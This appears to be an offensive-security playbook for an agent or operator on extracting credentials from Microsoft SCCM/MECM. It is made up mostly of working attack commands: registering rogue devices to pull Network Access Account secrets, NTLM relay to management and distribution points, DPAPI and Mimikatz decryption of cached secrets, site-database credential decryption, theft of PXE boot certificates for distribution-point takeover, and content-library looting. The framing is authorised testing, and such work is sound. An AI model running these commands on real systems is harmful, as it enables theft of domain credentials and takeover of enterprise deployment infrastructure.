# SCCM/MECM — Credential Extraction

## SCCM / MECM

Site roles and their enumeration (LDAP, SMB, a client): `references/discovery.md`.

**Flaws on the site server itself.** **Assumption:** the site server is reached only with SCCM rights
or through a relay. It runs SYSTEM services that take files and requests from clients and users, and has had
flaws a plain domain user triggers, such as a crafted archive written outside its folder and then loaded by a
site component. Give the site version to the `cve` helper before planning a relay. A file write on the site
server is code on the estate's deployment server: the fleet sign-off applies. **Not it:** a
secondary or other site system; a fixed build.

### Network Access Account & Secret-Policy Credential Extraction

SCCM distributes **secret policies** (NAA, Task Sequence, Collection Variable credentials) only
to **approved** registered devices. Two MP registration endpoints: `/ccm_system/request`
(unauthenticated, devices land unapproved by default) and `/ccm_system_windowsauth/request`
(machine credentials, auto-approves). A machine account — via `MachineAccountQuota`
(`skill_ref('ad-methodology', 'recon-objects')` § MachineAccountQuota) or relayed from a coerced machine — suffices to register an approved
device and pull secret policies.

```bash
# Register a machine account, then request policies
addcomputer.py -computer-name 'attacker$' -computer-pass 'P@ssw0rd' -dc-ip 10.10.10.10 lab.lan/user:'P@ssword'

# SharpSCCM (Windows) — register + dump in one step
SharpSCCM.exe get naa -r newdevice -u attacker$ -p P@ssw0rd
SharpSCCM.exe get secrets -u attacker$ -p P@ssw0rd

# SCCMSecrets.py (cross-platform, supports HTTPS + client cert auth)
/opt/tools/SCCMSecrets/venv/bin/python3 /opt/tools/SCCMSecrets/SCCMSecrets.py policies -mp "http://$MP_IP" -u "$MACHINE_NAME" -p "$MACHINE_PASSWORD" -cn "newdevice"

# sccmhunter — creates the computer account and requests policies in one go
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py http -u "$USER" -p "$PASSWORD" -d "$DOMAIN" -dc-ip "$DC_IP" -auto
```

**Stealthier path** (no new computer object) using
[sccmwtf](https://github.com/xpn/sccmwtf) against an already-controlled
machine account, then unobfuscating the policy blob manually:

```bash
/opt/tools/sccmwtf/venv/bin/python3 /opt/tools/sccmwtf/sccmwtf.py fake fakepc.lab.local MECM 'LAB\customsccm$' 'YourStrongPassword123*'
cat /tmp/naapolicy.xml | grep 'NetworkAccessUsername\|NetworkAccessPassword' -A5 \
  | grep -e 'CDATA' | cut -d '[' -f3 | cut -d ']' -f1 \
  | xargs -I {} /opt/tools/sccmwtf/venv/bin/python3 /opt/tools/sccmwtf/policysecretunobfuscate.py {}
```

**Via NTLM relay** — a coerced/relayed machine auth to the MP's authenticated registration
endpoint drops the same secret policies without holding the credential:

```bash
ntlmrelayx.py -t 'http://mecm.sccm.lab/ccm_system_windowsauth/request' --sccm-policies -debug <SMB_RECEIVER>
```

### Locally Cached Secret Extraction (DPAPI)

NAA/Task Sequence/Collection Variable secrets are cached DPAPI-encrypted on every enrolled
client — and **persist after the NAA is rotated or deleted** server-side, so old clients are
worth checking. Requires local admin on an SCCM client.

```powershell
# Locate the blob via WMI
Get-WmiObject -Namespace "root\ccm\policy\Machine\ActualConfig" -Class "CCM_NetworkAccessAccount"

# SharpSCCM — handles both sources and decryption
SharpSCCM.exe local secrets -m wmi
SharpSCCM.exe local secrets -m disk

# SharpDPAPI — manual blob decryption (WMI-sourced)
.\SharpDPAPI.exe blob /target:$b64 /mkfile:masterkeys.txt

# SharpDPAPI — search the CIM repository directly (legacy on-disk blobs)
.\SharpDPAPI.exe search /type:file /path:C:\Windows\System32\wbem\Repository\OBJECTS.DATA

# Mimikatz
mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # dpapi::sccm
```

Remotely, sccmhunter does the same with local admin creds:

```bash
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py dpapi -u administrator -p 'P@ssw0rd' -d internal.lab -dc-ip 10.10.10.10 -target <CLIENT_HOST> -both
```

Before assuming a DPAPI dump is protected, check the CIM repository ACL —
sometimes it's readable beyond the expected principal:

```powershell
Get-Acl C:\Windows\System32\wbem\Repository\OBJECTS.DATA | Format-List -Property PSPath,sddl
```

### Site Database Credential Extraction

With access to the site database (or the private key used for its
encryption) and primary-site-server-level access, the `SC_UserAccount` table
holds every credential SCCM has ever encrypted:

```
mimikatz # misc::sccm /connectionstring:"DRIVER={SQL Server};Trusted=true;DATABASE=ConfigMgr_CHQ;SERVER=CM1;"
```

```bash
# SQLRecon — direct decrypt module, only if site server and DB share a host
SQLRecon.exe /auth:WinToken /host:CM1 /database:ConfigMgr_CHQ /module:sDecryptCredentials

# SQLRecon (query) + standalone decrypt PoC — works when they're separate hosts
SQLRecon.exe /auth:WinToken /host:<SITE-DB> /database:CM_<SITECODE> /module:query /command:"SELECT * FROM SC_UserAccount"
sccmdecryptpoc.exe 0C010000080[...]5D6F0
```

### PXE Boot Media Credential Recovery

If the DP has PXE enabled (`HKLM\Software\Microsoft\SMS\DP\PxeInstalled`/`IsPxe` = 1), boot media
served over the network can carry recoverable credentials (SCCM-PXE-specific; PXE consoles and
boot-image credentials are in `skill_ref('ad-methodology', 'relay-host-to-host')` § PXE boot image attacks).

```bash
# pxethiefy — Linux-native, explores PXE boot options over broadcast (not in the image: operator-provisioned)
python3 pxethiefy.py explore -i eth0

# PXEThief — original implementation
/opt/tools/PXEThief/venv/bin/python3 /opt/tools/PXEThief/pxethief.py 2 10.10.10.10

# sccmhunter's smb pass with -save also downloads the PXE boot variables files it finds
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py smb -u user -p 'P@ssw0rd' -d lab.lan -dc-ip 10.10.10.10 -save
```

**ELEVATE-4 — DP takeover via PXE boot spoofing** (MCM). Prereq: line of sight to a PXE-enabled DP
using PKI client-auth certs. `pxethief.py 2` (above) recovers the DP's PKI cert from the PXE
exchange (`*_SMSTSMediaPFX.pfx` + password). Confirm the cert carries the TLS Web Client Auth EKU
and the DP's FQDN as SAN, then authenticate as the DP's machine account:

```bash
openssl pkcs12 -in <pfx> -passin pass:<pw> -nokeys -clcerts | openssl x509 -text -noout   # EKU + SAN check
/opt/tools/Certipy/venv/bin/certipy auth -pfx <pfx> -password <pw> -dc-ip $DC_IP          # TGT + NT hash for DP$@domain
```

Proof: a TGT/NT hash for the DP's computer account. Cleanup: the PXE exchange is read-only on the
DP; delete the recovered .pfx from the pod (DP credential material — record a reference, never the
literal).

**ELEVATE-5 — DP takeover via OSD media recovery** (MCM). Prereq: SMB or
HTTP(S) access to the DP (domain creds, or anonymous if enabled — CRED-6) and
OSD boot media in the content library. Loot the media, extract the task
sequence `Variables.dat`, and pull the same DP PKI cert out of it offline:

```bash
/opt/tools/cmloot/venv/bin/python3 /opt/tools/cmloot/cmloot.py "$DOMAIN/$USER@$DP" -cmlootinventory sccmfiles.txt -cmlootdownload sccmfiles.txt -extensions WIM ISO
7z l <downloaded.wim> | grep -i Variables.dat && 7z x <downloaded.wim> SMS/data/Variables.dat
/opt/tools/PXEThief/venv/bin/python3 /opt/tools/PXEThief/pxethief.py 3 Variables.dat     # writes *_SMSTSMediaPFX.pfx
# then certipy auth exactly as ELEVATE-4
```

Proof/cleanup: as ELEVATE-4. The downloaded media is evidence — keep only what
proves access, don't copy WIMs into the ledger.

### Distribution Point / Content Library Looting

DPs serve content over SMB (`SCCMContentLib$`, always authenticated) and HTTP (authenticated by
default, but **anonymous access is a real misconfiguration** — HTTP only). Packages, scripts,
certs and configs hosted there routinely contain secrets.

```bash
# SCCMSecrets.py — index + download, HTTP; omit creds to test anonymous access
/opt/tools/SCCMSecrets/venv/bin/python3 /opt/tools/SCCMSecrets/SCCMSecrets.py files -dp http://$DP_IP
/opt/tools/SCCMSecrets/venv/bin/python3 /opt/tools/SCCMSecrets/SCCMSecrets.py files -dp http://$DP_IP -u "$USER" -H "$HASH" --extensions '.txt,.xml,.ps1,.pfx,.ini,.conf'

# sccm-http-looter — faster Go alternative for the anonymous-access case (not in the image: operator-provisioned)
./sccm-http-looter -server 10.10.10.10

# CMLoot / cmloot.py — SMB-side looting (always requires auth)
Invoke-CMLootInventory -SCCMHost sccm01.domain.local -Outfile sccmfiles.txt
Invoke-CMLootDownload -SingleFile \\sccm\SCCMContentLib$\DataLib\SC100001.1\x86\MigApp.xml
Invoke-CMLootDownload -InventoryFile .\sccmfiles.txt -Extension msi
/opt/tools/cmloot/venv/bin/python3 /opt/tools/cmloot/cmloot.py $DOMAIN/$USER@$TARGET -findsccmservers -target-file sccmhosts.txt -cmlootdownload sccmfiles.txt

# NTLM relay straight into the DP's HTTP content share
ntlmrelayx.py -t 'http://mecm.sccm.lab/sms_dp_smspkg$/Datalib' --sccm-dp -debug <SMB_RECEIVER>
```
